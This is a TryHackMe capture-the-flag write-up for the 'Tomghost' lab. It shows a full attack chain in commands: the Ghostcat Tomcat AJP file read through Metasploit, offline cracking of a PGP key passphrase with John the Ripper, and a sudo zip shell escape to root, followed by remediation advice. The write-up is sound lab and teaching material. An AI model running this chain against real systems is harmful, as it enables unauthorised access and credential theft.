# Tomghost

- *Platform:* TryHackMe
- *Category:* Linux / Web Exploitation
- *Difficulty:* Easy
- *Topics:* Apache Tomcat AJP13, Ghostcat (CVE-2020-1938), PGP Cracking, GTFOBins (zip)

---

## 🎯 Objective
Exploit a vulnerable Apache Tomcat instance to gain initial credentials, pivot between users via encrypted PGP files, and escalate to root via a misconfigured sudo binary.

---

## 🔍 1. Enumeration

bash
nmap -sC -sV -p- -T4 <TARGET_IP>


*Open Ports:*
- 22/tcp — OpenSSH 7.2p2
- 53/tcp — tcpwrapped
- 8009/tcp — ajp13 (Apache JServ Protocol)
- 8080/tcp — Apache Tomcat 9.0.30

Port 8009 indicated potential exposure to the *Ghostcat* vulnerability.

---

## 💥 2. Exploitation Chain

### Step 1: Ghostcat (CVE-2020-1938)
Ghostcat is a file read/inclusion vulnerability in Tomcat's AJP connector that allows reading files inside the web application directory.

Using Metasploit:
bash
msfconsole
use auxiliary/admin/http/tomcat_ghostcat
set RHOSTS <TARGET_IP>
set FILENAME /WEB-INF/web.xml
run


*Result:* The web.xml file leaked credentials for the user skyfuck inside its description field.

---

### Step 2: Initial Access & PGP File Discovery
Logged in via SSH as skyfuck:
bash
ssh skyfuck@<TARGET_IP>


Found two files in the home directory:
- tryhackme.asc — Password-protected PGP private key
- credential.pgp — Encrypted PGP file

Copied both files to Kali:
bash
scp skyfuck@<TARGET_IP>:tryhackme.asc .
scp skyfuck@<TARGET_IP>:credential.pgp .


---

### Step 3: Cracking the PGP Key & Decrypting Credentials
1. Extracted the key hash using gpg2john:
bash
gpg2john tryhackme.asc > pgp.hash

2. Cracked the passphrase with John the Ripper:
bash
john --wordlist=/usr/share/wordlists/rockyou.txt pgp.hash

3. Fixed permissions and imported the key:
bash
chmod 600 tryhackme.asc
gpg --import tryhackme.asc

4. Decrypted credential.pgp:
bash
gpg --decrypt credential.pgp


*Result:* Obtained credentials for the user merlin.

---

### Step 4: Lateral Movement & Privilege Escalation
Logged in as merlin via SSH and checked sudo permissions:
bash
sudo -l


*Output:*
text
(root) NOPASSWD: /usr/bin/zip


Abused zip via GTFOBins to spawn a root shell:
bash
TF=$(mktemp -u)
sudo zip $TF /etc/hosts -T -TT 'sh #'


Verified root access and read the final flag:
bash
id
cat /root/root.txt


---

## 🛡️ 4. Remediation
- Patch Tomcat or disable/restrict the AJP connector (secretRequired="true" / firewall port 8009).
- Protect private PGP keys with strong passphrases and never store credentials alongside keys.
- Avoid NOPASSWD sudo rules on binaries like zip, vim, less, etc., which allow shell escape.

---

## 🧠 Key Takeaways
- Non-standard/connector ports like AJP (8009) can expose major CVEs.
- Encrypted key files can often be cracked offline with gpg2john + john.
- Always check sudo -l and cross-reference binaries with GTFOBins.
